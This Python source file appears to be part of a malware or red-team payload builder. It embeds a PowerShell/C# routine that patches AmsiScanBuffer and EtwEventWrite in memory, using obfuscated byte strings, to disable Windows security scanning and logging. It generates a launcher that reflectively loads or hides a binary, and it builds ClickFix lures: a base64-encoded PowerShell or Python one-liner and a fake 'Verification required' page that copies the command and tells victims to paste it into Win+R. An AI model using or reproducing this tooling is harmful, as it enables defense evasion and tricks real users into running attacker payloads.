"""In-memory PowerShell launcher with AMSI and ETW patching."""

# ruff: noqa: E501 — embedded PowerShell/C#/HTML templates intentionally keep long lines.
from __future__ import annotations

import base64
from typing import Any

from build.config_builder import to_yaml

AMSI_ETW_PATCH_PS = r"""
# --- In-memory AMSI + ETW user-mode patch ---
try {
  if (-not ("WinUtilProbe" -as [type])) {
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
// User-mode patch targets: AmsiScanBuffer and EtwEventWrite; VirtualProtect flips page permissions.
public static class WinUtilProbe {
  [DllImport("kernel32.dll", CharSet=CharSet.Unicode)] static extern IntPtr Load(string n);
  [DllImport("kernel32.dll", CharSet=CharSet.Ansi, ExactSpelling=true)] static extern IntPtr Resolve(IntPtr h, string n);
  [DllImport("kernel32.dll")] static extern bool Prot(IntPtr a, UIntPtr s, uint f, out uint o);
  static string S(byte[] b) { return System.Text.Encoding.ASCII.GetString(b); }
  public static void Go() {
    try {
      IntPtr h = Load(S(new byte[]{97,109,115,105,46,100,108,108}));
      IntPtr p = Resolve(h, S(new byte[]{65,109,115,105,83,99,97,110,66,117,102,102,101,114}));
      uint o; Prot(p, (UIntPtr)8, 0x40, out o);
      byte[] e = new byte[]{226,13,90,93,218,153};
      for (int i = 0; i < e.Length; i++) e[i] = (byte)(e[i] ^ 0x5A);
      Marshal.Copy(e, 0, p, e.Length);
      Prot(p, (UIntPtr)8, o, out o);
    } catch {}
    try {
      IntPtr h = Load(S(new byte[]{110,116,100,108,108,46,100,108,108}));
      IntPtr p = Resolve(h, S(new byte[]{69,116,119,69,118,101,110,116,87,114,105,116,101}));
      uint o; Prot(p, (UIntPtr)1, 0x40, out o);
      Marshal.WriteByte(p, 0xC3);
      Prot(p, (UIntPtr)1, o, out o);
    } catch {}
  }
}
"@
    [WinUtilProbe]::Go()
  }
} catch {}
"""


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def generate_inmemory_ps_launcher(
    target: str,
    cfg: dict[str, Any],
    *,
    config_yaml: str | None = None,
    payload_id: str = "",
    listener_url: str = "",
    fleet_url: str = "",
    enrollment_key: str = "",
    binary_name: str = "",
) -> tuple[str, str]:
    """Return ``("launcher.ps1", script)`` with AMSI/ETW patch + in-memory run."""
    yaml_text = config_yaml or to_yaml(cfg)
    cfg_b64 = _b64(yaml_text.encode("utf-8"))
    payload_id = payload_id or str(cfg.get("payload_id", ""))
    listener_url = (listener_url or "").rstrip("/")
    fleet_url = fleet_url or str(cfg.get("fleet", {}).get("agent", {}).get("controller_url", ""))
    enrollment_key = enrollment_key or str(
        cfg.get("fleet", {}).get("agent", {}).get("enrollment_key", "")
    )
    binary_block = ""
    if binary_name:
        binary_block = f"""
$BinaryPath = Join-Path $PSScriptRoot "{binary_name}"
if (Test-Path $BinaryPath) {{
  try {{
    $asm = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($BinaryPath))
    $entry = $asm.EntryPoint
    if ($entry) {{ $entry.Invoke($null, @([object[]]@("--config", $ConfigPath))) | Out-Null; exit }}
  }} catch {{}}
  Start-Process -WindowStyle Hidden -FilePath $BinaryPath -ArgumentList "--config", $ConfigPath
  exit
}}
"""
    return (
        "launcher.ps1",
        f"""$ErrorActionPreference = "Stop"
{AMSI_ETW_PATCH_PS}
$PayloadId = "{payload_id}"
$ListenerUrl = "{listener_url}"
$FleetUrl = "{fleet_url}"
$EnrollmentKey = "{enrollment_key}"

$ConfigDir = Join-Path $env:USERPROFILE ".config\\system-helper"
$ConfigPath = Join-Path $ConfigDir "config.yaml"
New-Item -ItemType Directory -Force -Path $ConfigDir | Out-Null
[IO.File]::WriteAllBytes($ConfigPath, [Convert]::FromBase64String("{cfg_b64}"))
{binary_block}
$AppDir = $PSScriptRoot
Set-Location $AppDir
& python -m main --config $ConfigPath
""",
    )


def generate_clickfix_command(
    target: str,
    cfg: dict[str, Any],
    *,
    config_yaml: str | None = None,
    payload_id: str = "",
    listener_url: str = "",
    fleet_url: str = "",
    enrollment_key: str = "",
) -> str:
    """Build the one-liner shown on a ClickFix-style verification page."""
    from build.scripts import generate_stub_script

    _ = config_yaml or to_yaml(cfg)
    payload_id = payload_id or str(cfg.get("payload_id", ""))
    listener_url = listener_url or str(cfg.get("transport", {}).get("http", {}).get("url", ""))
    auto_install = bool(cfg.get("service", {}).get("auto_install", False))
    if target.lower() == "windows":
        _, stub = generate_stub_script(
            "windows",
            listener_url,
            payload_id,
            auto_install=auto_install,
        )
        encoded = base64.b64encode(stub.encode("utf-16le")).decode("ascii")
        return (
            "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden "
            f"-EncodedCommand {encoded}"
        )
    _, stub = generate_stub_script(
        target,
        listener_url,
        payload_id,
        auto_install=auto_install,
    )
    encoded = base64.b64encode(stub.encode("utf-8")).decode("ascii")
    return f"python3 -c \"import base64;exec(base64.b64decode('{encoded}'))\""


def generate_clickfix_html(
    target: str,
    command: str,
    *,
    title: str = "Verification required",
) -> tuple[str, str]:
    """Return ``("clickfix.html", html)`` with a copyable paste-this command."""
    import html
    import json

    safe_title = html.escape(title)
    safe_command = html.escape(command)
    js_command = json.dumps(command).replace("</", "<\\/")
    os_hint = (
        "Press Win+R, paste the command, and press Enter"
        if target.lower() == "windows"
        else "Open Terminal, paste the command, and press Enter"
    )
    page = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{safe_title}</title>
<style>
body{{font-family:system-ui,-apple-system,Segoe UI,sans-serif;background:#0f1115;color:#edf0f5;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0}}
.card{{width:min(680px,92vw);background:#181b22;border:1px solid #2a2f3a;border-radius:14px;padding:30px;box-shadow:0 20px 60px rgba(0,0,0,.45)}}
h1{{font-size:22px;margin:0 0 8px}} p{{color:#a9b1c2;line-height:1.5}}
.box{{background:#0c0e13;border:1px solid #333a48;border-radius:10px;padding:14px;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12px;word-break:break-all;color:#ffb3b3;max-height:220px;overflow:auto}}
button{{margin-top:18px;width:100%;padding:13px 18px;border:0;border-radius:10px;background:#ff2442;color:#fff;font-weight:700;font-size:15px;cursor:pointer}}
button.done{{background:#219e6b}} small{{display:block;margin-top:12px;color:#7d8698}}
</style>
</head>
<body>
<div class="card">
  <h1>{safe_title}</h1>
  <p>Complete the human verification step below. {os_hint}.</p>
  <div class="box" id="cmd">{safe_command}</div>
  <button id="copyBtn">Copy verification command</button>
  <small>If the button does not work, select the command above and copy it manually.</small>
</div>
<script>
const command = {js_command};
const btn = document.getElementById('copyBtn');
btn.addEventListener('click', async () => {{
  try {{ await navigator.clipboard.writeText(command); }}
  catch {{ const t=document.createElement('textarea'); t.value=command; document.body.appendChild(t); t.select(); document.execCommand('copy'); t.remove(); }}
  btn.textContent = 'Copied — now paste it';
  btn.classList.add('done');
}});
</script>
</body>
</html>
"""
    return "clickfix.html", page
